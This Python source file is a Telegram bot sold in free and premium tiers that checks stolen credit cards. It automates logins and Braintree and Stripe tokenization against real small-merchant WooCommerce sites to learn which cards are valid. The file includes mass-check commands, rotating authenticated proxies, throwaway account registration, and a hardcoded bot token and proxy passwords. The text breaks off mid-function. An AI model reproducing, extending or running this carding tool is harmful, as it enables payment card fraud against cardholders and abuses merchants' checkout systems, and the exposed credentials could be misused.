import asyncio
import re
import random
import base64
import httpx
import requests
import urllib3
from telegram import Update
from telegram.ext import Application, CommandHandler, ContextTypes, MessageHandler, filters
from telegram.constants import ParseMode
from user_agent import generate_user_agent
import sqlite3
from datetime import datetime
import os
import logging
import time
import secrets
import uuid
import string

# Disable SSL warnings
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# Setup logging with UTF-8 encoding for Windows compatibility
import sys

# Configure console handler with UTF-8 encoding
console_handler = logging.StreamHandler(sys.stdout)
console_handler.setLevel(logging.INFO)
console_handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))

# Configure file handler with UTF-8 encoding
file_handler = logging.FileHandler('bot.log', encoding='utf-8')
file_handler.setLevel(logging.INFO)
file_handler.setFormatter(logging.Formatter('%(asctime)s - %(name)s - %(levelname)s - %(message)s'))

# Setup logging
logging.basicConfig(
    level=logging.INFO,
    handlers=[console_handler, file_handler]
)
logger = logging.getLogger(__name__)

# Set console to UTF-8 mode on Windows
if sys.platform == 'win32':
    try:
        sys.stdout.reconfigure(encoding='utf-8')
    except:
        pass

# Bot Token
BOT_TOKEN = "7342604635:AAH1YOIBrz7IuZlWNhLNVQSFUk3MeqFhzTo"
OWNER_ID = 6344356140  # Replace with your Telegram user ID

# Cooldown settings
COOLDOWN_SECONDS = 8
user_cooldowns = {}  # Track last check time for each user

# Proxy settings (Owner only)
AVAILABLE_PROXIES = [
    "142.111.48.253:7030:pnjpggav:5h0ky9d9x5if",
    "198.23.239.134:6540:pnjpggav:5h0ky9d9x5if",
    "45.38.107.97:6014:pnjpggav:5h0ky9d9x5if",
    "107.172.163.27:6543:pnjpggav:5h0ky9d9x5if",
    "64.137.96.74:6641:pnjpggav:5h0ky9d9x5if",
    "154.203.43.247:5536:pnjpggav:5h0ky9d9x5if",
    "84.247.60.125:6095:pnjpggav:5h0ky9d9x5if",
    "216.10.27.159:6837:pnjpggav:5h0ky9d9x5if",
    "142.111.67.146:5611:pnjpggav:5h0ky9d9x5if",
    "142.147.128.93:6593:pnjpggav:5h0ky9d9x5if",
]
use_proxy = False  # Owner can toggle this
current_proxy_index = 0

def get_proxy():
    """Get next proxy in rotation"""
    global current_proxy_index
    if not use_proxy or not AVAILABLE_PROXIES:
        return None
    
    proxy_str = AVAILABLE_PROXIES[current_proxy_index]
    current_proxy_index = (current_proxy_index + 1) % len(AVAILABLE_PROXIES)
    
    # Format: IP:PORT:USER:PASS -> http://USER:PASS@IP:PORT
    parts = proxy_str.split(':')
    if len(parts) == 4:
        ip, port, user, password = parts
        proxy_url = f"http://{user}:{password}@{ip}:{port}"
        return proxy_url  # Return string, not dict
    return None

# Database setup
def init_db():
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS users
                 (user_id INTEGER PRIMARY KEY, 
                  username TEXT, 
                  rank TEXT DEFAULT 'free',
                  registered_at TEXT)''')
    conn.commit()
    conn.close()

def get_user_rank(user_id):
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute("SELECT rank FROM users WHERE user_id = ?", (user_id,))
    result = c.fetchone()
    conn.close()
    return result[0] if result else None

def register_user(user_id, username):
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute("SELECT user_id FROM users WHERE user_id = ?", (user_id,))
    if c.fetchone():
        conn.close()
        return False
    c.execute("INSERT INTO users VALUES (?, ?, 'free', ?)", 
              (user_id, username, datetime.now().isoformat()))
    conn.commit()
    conn.close()
    return True

def update_user_rank(user_id, rank):
    conn = sqlite3.connect('users.db')
    c = conn.cursor()
    c.execute("UPDATE users SET rank = ? WHERE user_id = ?", (rank, user_id))
    conn.commit()
    conn.close()

def check_cooldown(user_id):
    """Check if user is on cooldown. Returns (on_cooldown, remaining_seconds)"""
    current_time = time.time()
    
    # Owner has no cooldown
    if user_id == OWNER_ID:
        return False, 0
    
    if user_id in user_cooldowns:
        time_passed = current_time - user_cooldowns[user_id]
        if time_passed < COOLDOWN_SECONDS:
            remaining = int(COOLDOWN_SECONDS - time_passed)
            return True, remaining
    
    return False, 0

def update_cooldown(user_id):
    """Update the last check time for a user"""
    user_cooldowns[user_id] = time.time()
    logger.info(f"⏱️ Cooldown set for user {user_id} - {COOLDOWN_SECONDS}s")

async def get_bin_info(bin_number):
    """Get BIN information"""
    proxy = get_proxy()  # Use proxy if available
    try:
        async with httpx.AsyncClient(timeout=10.0, follow_redirects=True, proxy=proxy) as client:
            response = await client.get(f"https://lookup.binlist.net/{bin_number}")
            if response.status_code == 200:
                data = response.json()
                return {
                    'bank': data.get('bank', {}).get('name', 'Unknown'),
                    'country': data.get('country', {}).get('name', 'Unknown'),
                    'type': data.get('type', 'Unknown'),
                    'brand': data.get('brand', 'Unknown')
                }
            elif response.status_code == 429:
                logger.warning(f"BIN lookup rate limited for {bin_number}")
                return {
                    'bank': 'Rate Limited',
                    'country': 'Rate Limited', 
                    'type': 'Unknown',
                    'brand': 'Unknown'
                }
    except Exception as e:
        logger.warning(f"BIN lookup failed for {bin_number}: {e}")
    
    return {
        'bank': 'Unknown',
        'country': 'Unknown', 
        'type': 'Unknown',
        'brand': 'Unknown'
    }

def getstr(s, start, end):
    """Extract string between start and end markers"""
    try:
        return s.split(start)[1].split(end)[0]
    except:
        return ''

def generate_random_email():
    """Generate random email"""
    username = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=random.randint(6, 10)))
    domain = random.choice(['@gmail.com', '@yahoo.com', '@hotmail.com', '@outlook.com', '@aol.com', '@icloud.com'])
    return username + domain

def generate_boundary():
    """Generate WebKit form boundary"""
    return 'WebKitFormBoundary' + ''.join(random.choices(string.ascii_letters + string.digits, k=16))

def find_between(text, startStr, endStr):
    """Extract string between start and end markers"""
    startIndex = text.find(startStr)
    if startIndex == -1:
        return ""
    startIndex += len(startStr)
    endIndex = text.find(endStr, startIndex)
    if endIndex == -1:
        return ""
    return text[startIndex:endIndex]

async def get_random_user():
    """Get random user data from randomuser.me API - ASYNC version"""
    try:
        async with httpx.AsyncClient(timeout=15.0) as client:
            response = await client.get("https://randomuser.me/api/?nat=us")
            son = response.json()
            firstn = son['results'][0]['name']['first']
            email = son['results'][0]['email']
            return firstn, email
    except:
        # Fallback to generated email
        return "John", generate_random_email()

async def mb3(cc, mm, yy, cvc):
    logger.info(f"Starting card check for: {cc[:6]}****{cc[-4:]}")
    
    # Get proxy if enabled
    proxy = get_proxy()
    if proxy:
        # Extract IP:PORT from proxy URL for logging
        proxy_ip = proxy.split('@')[1] if '@' in proxy else proxy.replace('http://', '')
        logger.info(f"Using proxy: {proxy_ip}")
    else:
        logger.info("No proxy - direct connection")
    
    try:
        emails = [
            "saxerab985@confmin.com",
            "gojija2820@bflcafe.com",
            "sexiceg204@cantozil.com",
            "lisayo5358@ikowat.com",
            "ciwodew596@confmin.com",
            "biyoy24509@cantozil.com",
            "davota6428@cantozil.com",
            "taban46838@cantozil.com",
            "joberih412@ikowat.com",
            "dekeh49661@bflcafe.com",
            "vepahi4080@confmin.com",
            "xesobob413@confmin.com",
            "pifijij182@ikowat.com",
            "gelad24920@cantozil.com",
            "bifeb33348@bflcafe.com"
        ]
        email = random.choice(emails)
        user = generate_user_agent()
        logger.info(f"Using email: {email}")

        async with httpx.AsyncClient(timeout=30.0, follow_redirects=True, proxy=proxy) as client:
            headers = {
                'authority': 'www.tea-and-coffee.com',
                'user-agent': user,
                'content-type': 'application/x-www-form-urlencoded',
            }
            try:
                logger.info("Step 1: Getting login page...")
                response = await client.get('https://www.tea-and-coffee.com/account', headers=headers)
                nonce = re.search(r'name="woocommerce-login-nonce" value="(.*?)"', response.text).group(1)
                logger.info(f"Step 1: Success - Got nonce")
            except Exception as e:
                logger.error(f"Step 1 failed: {str(e)}")
                return f'Error: 1st request failed - {str(e)}'

            data = {
                'username': email,
                'password': 'A@Amir5520055',
                'woocommerce-login-nonce': nonce,
                '_wp_http_referer': '/account/add-payment-method',
                'login': 'Log in',
            }
            try:
                logger.info("Step 2: Logging in...")
                response = await client.post(
                    'https://www.tea-and-coffee.com/account',
                    headers=headers,
                    data=data,
                )
                logger.info(f"Step 2: Success - Login completed")
            except Exception as e:
                logger.error(f"Step 2 failed: {str(e)}")
                return f'Error: 2nd request failed - {str(e)}'
                
            headers.update({
                'referer': 'https://www.tea-and-coffee.com/account/payment-methods',
            })
            try:
                logger.info("Step 3: Getting payment method page...")
                response = await client.get(
                    'https://www.tea-and-coffee.com/account/add-payment-method-custom',
                    headers=headers,
                )

                nonce = re.search(r'name="woocommerce-add-payment-method-nonce" value="(.*?)"', response.text).group(1)
                client_nonce = re.search(r'client_token_nonce":"([^"]+)"', response.text).group(1)
                logger.info(f"Step 3: Success - Got payment nonces")
            except Exception as e:
                logger.error(f"Step 3 failed: {str(e)}")
                return f'Error: 3rd request failed - {str(e)}'
                
            headers.update({
                'x-requested-with': 'XMLHttpRequest',
                'referer': 'https://www.tea-and-coffee.com/account/add-payment-method-custom',
            })

            data = {
                'action': 'wc_braintree_credit_card_get_client_token',
                'nonce': client_nonce,
            }

            try:
                logger.info("Step 4: Getting client token...")
                response = await client.post(
                    'https://www.tea-and-coffee.com/wp-admin/admin-ajax.php',
                    headers=headers,
                    data=data,
                )
                
                enc = response.json()['data']
                dec = base64.b64decode(enc).decode('utf-8')
                authorization = re.findall(r'"authorizationFingerprint":"(.*?)"', dec)[0]
                logger.info(f"Step 4: Success - Got authorization token")
            except Exception as e:
                logger.error(f"Step 4 failed: {str(e)}")
                return f'Error: 4th request failed - {str(e)}'

            headersn = {
                'authority': 'payments.braintree-api.com',
                'accept': '*/*',
                'accept-language': 'ar-EG,ar;q=0.9,en-US;q=0.8,en;q=0.7',
                'authorization': f'Bearer {authorization}',
                'braintree-version': '2018-05-10',
                'content-type': 'application/json',
                'origin': 'https://assets.braintreegateway.com',
                'referer': 'https://assets.braintreegateway.com/',
                'sec-ch-ua': '"Not-A.Brand";v="99", "Chromium";v="124"',
                'sec-ch-ua-mobile': '?1',
                'sec-ch-ua-platform': '"Android"',
                'sec-fetch-dest': 'empty',
                'sec-fetch-mode': 'cors',
                'sec-fetch-site': 'cross-site',
                'user-agent': user,
            }

            json_data = {
                'clientSdkMetadata': {
                    'source': 'client',
                    'integration': 'custom',
                    'sessionId': '3702b387-b798-4a86-a417-bb80fdbfc0ae',
                },
                'query': 'mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) { tokenizeCreditCard(input: $input) { token } }',
                'variables': {
                    'input': {
                        'creditCard': {
                            'number': cc,
                            'expirationMonth': mm,
                            'expirationYear': yy,
                            'cvv': cvc,
                        },
                        'options': {
                            'validate': False,
                        },
                    },
                },
            }
            try:
                logger.info("Step 5: Tokenizing card...")
                response = await client.post(
                    'https://payments.braintree-api.com/graphql',
                    headers=headersn,
                    json=json_data,
                )

                tok = response.json()['data']['tokenizeCreditCard']['token']
                logger.info(f"Step 5: Success - Card tokenized")
            except Exception as e:
                logger.error(f"Step 5 failed: {str(e)}")
                return f'Error: 5th request failed - {str(e)}'

            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
                'accept-language': 'en-US,en;q=0.9',
                'cache-control': 'no-cache',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': 'https://www.tea-and-coffee.com',
                'pragma': 'no-cache',
                'priority': 'u=0, i',
                'referer': 'https://www.tea-and-coffee.com/account/add-payment-method-custom',
                'sec-ch-ua': '"Microsoft Edge";v="131", "Chromium";v="131", "Not_A Brand";v="24"',
                'sec-ch-ua-mobile': '?0',
                'sec-ch-ua-platform': '"Windows"',
                'sec-fetch-dest': 'document',
                'sec-fetch-mode': 'navigate',
                'sec-fetch-site': 'same-origin',
                'sec-fetch-user': '?1',
                'upgrade-insecure-requests': '1',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0',
            }

            data = {
                'payment_method': 'braintree_credit_card',
                'wc-braintree-credit-card-card-type': 'visa',
                'wc-braintree-credit-card-3d-secure-enabled': '',
                'wc-braintree-credit-card-3d-secure-verified': '',
                'wc-braintree-credit-card-3d-secure-order-total': '20.78',
                'wc_braintree_credit_card_payment_nonce': tok,
                'wc_braintree_device_data': '',
                'wc-braintree-credit-card-tokenize-payment-method': 'true',
                'woocommerce-add-payment-method-nonce': nonce,
                '_wp_http_referer': '/account/add-payment-method-custom',
                'woocommerce_add_payment_method': '1',
            }
            try:
                logger.info("Step 6: Adding payment method...")
                response = await client.post(
                    'https://www.tea-and-coffee.com/account/add-payment-method-custom',
                    headers=headers,
                    data=data
                )
                if 'Nice! New payment method added' in response.text or 'Payment method successfully added.' in response.text:
                    logger.info("✅ Card Approved!")
                    return '1000: Approved'
                else:
                    text = response.text
                    pattern = r'<ul class="woocommerce-error" role="alert">\s*<li>\s*Status code\s*([^<]+)\s*</li>'
                    
                    match = re.search(pattern, text)
                    if match:
                        result = match.group(1).strip()
                        logger.info(f"❌ Card Declined: {result}")
                        if 'risk_threshold' in text:
                            return "RISK_BIN: Retry Later"
                        return result
                    return "Unknown Error"
            except Exception as e:
                logger.error(f"Step 6 failed: {str(e)}")
                return f'Error: 6th request failed - {str(e)}'

    except Exception as e:
        logger.error(f"❌ Fatal error in mb3: {str(e)}", exc_info=True)
        return f'Error: {e}'

def parse_card(card_string):
    """Parse card information from string"""
    card_string = card_string.strip()
    parts = re.split(r'[|/:\s]+', card_string)
    
    if len(parts) >= 4:
        return parts[0], parts[1], parts[2], parts[3]
    return None, None, None, None

async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    
    logger.info(f"👋 /start command by @{username} (ID: {user_id})")
    
    rank = get_user_rank(user_id)
    if not rank:
        message = (
            "🔰 <b>Welcome to Braintree Card Checker Bot!</b>\n\n"
            "⚠️ You are not registered yet.\n"
            "📝 Use /register to get started!\n\n"
            "💡 Type /cmds to see all available commands."
        )
    else:
        rank_emoji = {"free": "🆓", "premium": "💎", "owner": "👑"}
        message = (
            f"👋 <b>Welcome back!</b>\n\n"
            f"👤 <b>User:</b> @{username}\n"
            f"🎖 <b>Rank:</b> {rank_emoji.get(rank, '🔰')} {rank.upper()}\n\n"
            f"💡 Type /cmds to see all available commands."
        )
    
    await update.message.reply_text(message, parse_mode=ParseMode.HTML)

async def register_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    
    logger.info(f"📝 /register command by @{username} (ID: {user_id})")
    
    if user_id == OWNER_ID:
        rank = get_user_rank(user_id)
        if not rank:
            conn = sqlite3.connect('users.db')
            c = conn.cursor()
            c.execute("INSERT INTO users VALUES (?, ?, 'owner', ?)", 
                     (user_id, username, datetime.now().isoformat()))
            conn.commit()
            conn.close()
            await update.message.reply_text(
                "👑 <b>Owner Account Created!</b>\n\n"
                "✅ You have been registered as the Owner.",
                parse_mode=ParseMode.HTML
            )
        else:
            await update.message.reply_text(
                "⚠️ You are already registered!",
                parse_mode=ParseMode.HTML
            )
        return
    
    if register_user(user_id, username):
        await update.message.reply_text(
            "✅ <b>Registration Successful!</b>\n\n"
            f"👤 <b>Username:</b> @{username}\n"
            f"🎖 <b>Rank:</b> 🆓 FREE\n\n"
            "💡 Type /cmds to see available commands.\n"
            "💎 Ask admin for premium access!",
            parse_mode=ParseMode.HTML
        )
    else:
        await update.message.reply_text(
            "⚠️ <b>You are already registered!</b>",
            parse_mode=ParseMode.HTML
        )

async def cmds_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    rank = get_user_rank(user_id)
    
    if not rank:
        await update.message.reply_text(
            "⚠️ Please register first using /register",
            parse_mode=ParseMode.HTML
        )
        return
    
    message = (
        "📋 <b>Available Commands:</b>\n\n"
        "🔹 /start - Start the bot\n"
        "🔹 /register - Register your account\n"
        "🔹 /cmds - Show this help message\n"
        "🔹 /b3 &lt;card&gt; - Check single card (Braintree)\n"
        "   <i>Format: 4532xxxxxxxx1234|12|2025|123</i>\n"
        f"   ⏱️ <i>Cooldown: {COOLDOWN_SECONDS}s between checks</i>\n"
        "🔹 /chk &lt;card&gt; - Check single card (Stripe - Quick!)\n"
        "   <i>Format: 4532xxxxxxxx1234|12|2025|123</i>\n"
        "   ⚡ <i>No Cooldown!</i>\n\n"
    )
    
    if rank in ['premium', 'owner']:
        message += (
            "💎 <b>Premium Commands:</b>\n"
            "🔹 /mb3 - Mass card check (Braintree)\n"
            "   <i>Send cards in next message (one per line)</i>\n"
            f"   ⏱️ <i>Cooldown: {COOLDOWN_SECONDS}s between checks</i>\n"
            "🔹 /mchk - Mass card check (Stripe - Quick!)\n"
            "   <i>Send cards in next message (one per line)</i>\n"
            "   ⚡ <i>No Cooldown!</i>\n\n"
        )
    
    if rank == 'owner' or user_id == OWNER_ID:
        proxy_status = "ON" if use_proxy else "OFF"
        message += (
            "👑 <b>Owner Commands:</b>\n"
            "🔹 /givepremium &lt;user_id&gt; - Grant premium\n"
            "🔹 /removepremium &lt;user_id&gt; - Remove premium\n"
            f"🔹 /proxy - Manage proxies (Currently: {proxy_status})\n"
            "⭐ <i>Owner has no cooldown restrictions</i>\n"
        )
    
    await update.message.reply_text(message, parse_mode=ParseMode.HTML)

async def b3_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    rank = get_user_rank(user_id)
    
    logger.info(f"📝 /b3 command by @{username} (ID: {user_id}, Rank: {rank})")
    
    if not rank:
        await update.message.reply_text(
            "⚠️ Please register first using /register",
            parse_mode=ParseMode.HTML
        )
        return
    
    # Check cooldown
    on_cooldown, remaining = check_cooldown(user_id)
    if on_cooldown:
        await update.message.reply_text(
            f"⏱️ <b>Cooldown Active!</b>\n\n"
            f"Please wait <b>{remaining} seconds</b> before checking another card.\n"
            f"This prevents gateway abuse and keeps the service running! 🛡️",
            parse_mode=ParseMode.HTML
        )
        logger.info(f"⏱️ Cooldown blocked check by @{username} ({remaining}s remaining)")
        return
    
    if not context.args:
        await update.message.reply_text(
            "❌ <b>Invalid Format!</b>\n\n"
            "📝 Usage: /b3 4532xxxxxxxx1234|12|2025|123\n"
            "📝 Or: /b3 4532xxxxxxxx1234/12/2025/123",
            parse_mode=ParseMode.HTML
        )
        return
    
    card_string = ' '.join(context.args)
    cc, mm, yy, cvc = parse_card(card_string)
    
    if not all([cc, mm, yy, cvc]):
        await update.message.reply_text(
            "❌ <b>Invalid Card Format!</b>\n\n"
            "📝 Use: /b3 4532xxxxxxxx1234|12|2025|123",
            parse_mode=ParseMode.HTML
        )
        return
    
    logger.info(f"💳 Checking card: {cc[:6]}****{cc[-4:]}|{mm}|{yy}|***")
    
    # Send processing message
    processing_msg = await update.message.reply_text(
        "⏳ <b>Processing your card...</b>",
        parse_mode=ParseMode.HTML
    )
    
    # Get BIN info
    bin_info = await get_bin_info(cc[:6])
    
    # Check card
    result = await mb3(cc, mm, yy, cvc)
    
    # Set cooldown after check
    update_cooldown(user_id)
    
    logger.info(f"🔍 Result: {result}")
    
    # Determine status
    # CVV decline means card number is valid!
    if ('Nice! New payment method added' in result or 'Approved' in result or '1000: Approved' in result or 
        '2010: Card Issuer Declined CVV' in result or 'Declined CVV (N7)' in result):
        status = "✅ <b>APPROVED</b>"
        status_emoji = "✅"
        # Add note if CVV was declined
        if 'CVV' in result or 'N7' in result:
            status = "✅ <b>APPROVED (CCN Valid)</b>"
        logger.info(f"✅ Card APPROVED for @{username}")
    elif 'Error' in result:
        status = "❌ <b>ERROR</b>"
        status_emoji = "❌"
        logger.warning(f"⚠️ Card ERROR for @{username}: {result}")
    else:
        status = "❌ <b>DECLINED</b>"
        status_emoji = "❌"
        logger.info(f"❌ Card DECLINED for @{username}: {result}")
    
    # Format card for display
    card_display = f"<code>{cc}|{mm}|{yy}|{cvc}</code>"
    
    # Add cooldown info for non-owners
    cooldown_text = f"\n⏱️ <b>Cooldown:</b> {COOLDOWN_SECONDS}s" if user_id != OWNER_ID else ""
    
    response = (
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔥 <b>Braintree Auth [/b3]</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"💳 <b>Card:</b> {card_display}\n"
        f"{status_emoji} <b>Status:</b> {status}\n"
        f"📝 <b>Response:</b> <code>{result}</code>\n\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"ℹ️ <b>Info:</b> <code>{bin_info['type']} - {bin_info['brand']}</code>\n"
        f"🏦 <b>Bank:</b> <code>{bin_info['bank']}</code>\n"
        f"🌍 <b>Country:</b> <code>{bin_info['country']}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>Checked by:</b> @{update.effective_user.username or 'Unknown'}\n"
        f"🎖 <b>Rank:</b> {rank.upper()}{cooldown_text}"
    )
    
    await processing_msg.edit_text(response, parse_mode=ParseMode.HTML)

async def mb3_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    username = update.effective_user.username or "Unknown"
    rank = get_user_rank(user_id)
    
    logger.info(f"📝 /mb3 command by @{username} (ID: {user_id}, Rank: {rank})")
    
    if not rank:
        await update.message.reply_text(
            "⚠️ Please register first using /register",
            parse_mode=ParseMode.HTML
        )
        return
    
    if rank not in ['premium', 'owner']:
        await update.message.reply_text(
            "❌ <b>Premium Feature!</b>\n\n"
            "💎 This command is only available for Premium and Owner users.\n"
            "📞 Contact admin to upgrade your account.",
            parse_mode=ParseMode.HTML
        )
        return
    
    # Check cooldown for mass check too
    on_cooldown, remaining = check_cooldown(user_id)
    if on_cooldown:
        await update.message.reply_text(
            f"⏱️ <b>Cooldown Active!</b>\n\n"
            f"Please wait <b>{remaining} seconds</b> before starting another check.\n"
            f"This prevents gateway abuse and keeps the service running! 🛡️",
            parse_mode=ParseMode.HTML
        )
        logger.info(f"⏱️ Cooldown blocked mass check by @{username} ({remaining}s remaining)")
        return
    
    await update.message.reply_text(
        "📝 <b>Mass Card Check Started!</b>\n\n"
        "Please send your cards (one per line) in the next message.\n"
        "Format: 4532xxxxxxxx1234|12|2025|123\n\n"
        "⚠️ Send /cancel to cancel this operation.",
        parse_mode=ParseMode.HTML
    )
    
    context.user_data['awaiting_cards'] = True

async def handle_mass_cards(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not context.user_data.get('awaiting_cards'):
        return
    
    username = update.effective_user.username or "Unknown"
    check_type = context.user_data.get('awaiting_cards_type', 'mb3')  # Default to mb3
    context.user_data['awaiting_cards'] = False
    context.user_data['awaiting_cards_type'] = None
    
    cards_text = update.message.text
    cards = cards_text.strip().split('\n')
    
    logger.info(f"📦 Mass check started by @{username} - {len(cards)} cards - Type: {check_type}")
    
    if len(cards) > 10:
        await update.message.reply_text(
            "⚠️ Maximum 10 cards per mass check!",
            parse_mode=ParseMode.HTML
        )
        return
    
    processing_msg = await update.message.reply_text(
        f"⏳ Processing {len(cards)} cards...",
        parse_mode=ParseMode.HTML
    )
    
    results = []
    approved_count = 0
    declined_count = 0
    error_count = 0
    
    for i, card in enumerate(cards, 1):
        cc, mm, yy, cvc = parse_card(card)
        if not all([cc, mm, yy, cvc]):
            results.append(f"{i}. ❌ Invalid format: {card}")
            error_count += 1
            continue
        
        # Use different check function based on type
        if check_type == 'mchk':
            result = await stripe_auth2(cc, mm, yy, cvc)
            # Check for approval in Stripe response
            if 'Succeeded' in result or '3D Secure' in result:
                results.append(f"{i}. ✅ {cc}|{mm}|{yy}|{cvc} - {result}")
                approved_count += 1
            else:
                results.append(f"{i}. ❌ {cc}|{mm}|{yy}|{cvc} - {result}")
                if 'Error' not in result and '[Stripe Error]' not in result:
                    declined_count += 1
                else:
                    error_count += 1
        else:  # mb3
            result = await mb3(cc, mm, yy, cvc)
            # CVV decline means card number is valid!
            if ('Nice! New payment method added' in result or 'Approved' in result or '1000: Approved' in result or
                '2010: Card Issuer Declined CVV' in result or 'Declined CVV (N7)' in result):
                # Add CCN Valid note for CVV declines
                display_result = result + " [CCN Valid]" if ('CVV' in result or 'N7' in result) else result
                results.append(f"{i}. ✅ {cc}|{mm}|{yy}|{cvc} - {display_result}")
                approved_count += 1
            else:
                results.append(f"{i}. ❌ {cc}|{mm}|{yy}|{cvc} - {result}")
                declined_count += 1
    
    logger.info(f"📊 Mass check completed: {approved_count} approved, {declined_count} declined, {error_count} errors")
    
    # Set cooldown after mass check (applies to entire batch)
    user_id = update.effective_user.id
    update_cooldown(user_id)
    
    # Set appropriate header based on check type
    header_name = "Mass Check Results [/mchk]" if check_type == 'mchk' else "Mass Check Results [/mb3]"
    
    response = (
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🔥 <b>{header_name}</b>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        f"<code>{''.join([r + chr(10) for r in results])}</code>\n"
        f"━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"👤 <b>Checked by:</b> @{update.effective_user.username or 'Unknown'}\n"
        f"⏱️ <b>Cooldown:</b> {COOLDOWN_SECONDS}s before next check"
    )
    
    await processing_msg.edit_text(response, parse_mode=ParseMode.HTML)

async def give_premium_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id != OWNER_ID:
        await update.message.reply_text(
            "❌ <b>Owner Only!</b>\n\nThis command is only for the bot owner.",
            parse_mode=ParseMode.HTML
        )
        return
    
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: /givepremium &lt;user_id&gt;",
            parse_mode=ParseMode.HTML
        )
        return
    
    target_id = int(context.args[0])
    rank = get_user_rank(target_id)
    
    if not rank:
        await update.message.reply_text(
            "❌ User not registered!",
            parse_mode=ParseMode.HTML
        )
        return
    
    update_user_rank(target_id, 'premium')
    await update.message.reply_text(
        f"✅ <b>Premium Granted!</b>\n\nUser ID: <code>{target_id}</code> is now Premium!",
        parse_mode=ParseMode.HTML
    )

async def remove_premium_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if user_id != OWNER_ID:
        await update.message.reply_text(
            "❌ <b>Owner Only!</b>\n\nThis command is only for the bot owner.",
            parse_mode=ParseMode.HTML
        )
        return
    
    if not context.args:
        await update.message.reply_text(
            "❌ Usage: /removepremium &lt;user_id&gt;",
            parse_mode=ParseMode.HTML
        )
        return
    
    target_id = int(context.args[0])
    rank = get_user_rank(target_id)
    
    if not rank:
        await update.message.reply_text(
            "❌ User not registered!",
            parse_mode=ParseMode.HTML
        )
        return
    
    update_user_rank(target_id, 'free')
    await update.message.reply_text(
        f"✅ <b>Premium Removed!</b>\n\nUser ID: <code>{target_id}</code> is now Free tier.",
        parse_mode=ParseMode.HTML
    )

async def cancel_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    context.user_data['awaiting_cards'] = False
    await update.message.reply_text(
        "❌ Operation cancelled.",
        parse_mode=ParseMode.HTML
    )

async def register_stripe_account(domain, proxy=None):
    """Register a new account and return cookies - Flask style"""
    try:
        # Generate random email for this account
        random_string = ''.join(random.choices('abcdefghijklmnopqrstuvwxyz0123456789', k=10))
        email = f"{random_string}@gmail.com"
        
        logger.info(f"Registering new account with email: {email}")
        
        async with httpx.AsyncClient(timeout=30.0, follow_redirects=True, proxy=proxy, verify=False) as client:
            # Step 1: Get registration page
            headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9',
                'cache-control': 'max-age=0',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
            }
            
            response = await client.get(f'{domain}/my-account/', headers=headers)
            
            # Extract registration nonce
            nonce_match = re.search(r'name="woocommerce-register-nonce"\s+value="([^"]+)"', response.text)
            if not nonce_match:
                logger.error("Could not find registration nonce")
                return None
            
            register_nonce = nonce_match.group(1)
            logger.info(f"Got registration nonce: {register_nonce[:10]}...")
            
            # Step 2: Submit registration
            register_headers = {
                'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
                'accept-language': 'en-US,en;q=0.9',
                'cache-control': 'max-age=0',
                'content-type': 'application/x-www-form-urlencoded',
                'origin': domain,
                'referer': f'{domain}/my-account/',
                'user-agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/140.0.0.0 Safari/537.36',
            }
            
            register_data = {
                'email': email,
                'woocommerce-register-nonce': register_nonce,
                '_wp_http_referer': '/my-account/',
                'register': 'Register'
            }
            
            response = await client.post(f'{domain}/my-account/', headers=register_headers, data=register_data)
            
            # Get cookies from the client - keep as CookieJar to handle duplicates
            if not client.cookies:
                logger.error("No cookies received after registration")
                return None
            
            logger.info(f"Account registered successfully! Got {len(list(client.cookies))} cookies")
            # Return the CookieJar object directly (supports duplicate cookie names)
            return client.cookies
            
    except Exception as e:
        logger.error(f"Error registering account: {e}")
        return None

async def stripe_auth2(cc, mm, yy, cvv):
    """Check card using steepvillagehall.org.uk - FAST async version with Flask-style registration"""
    if len(yy) == 4:
        yy = yy[-2:]
    
    domain = 'https://steepvillagehall.org.uk'
    web = generate_boundary()
    
    proxy = get_proxy()
    if proxy:
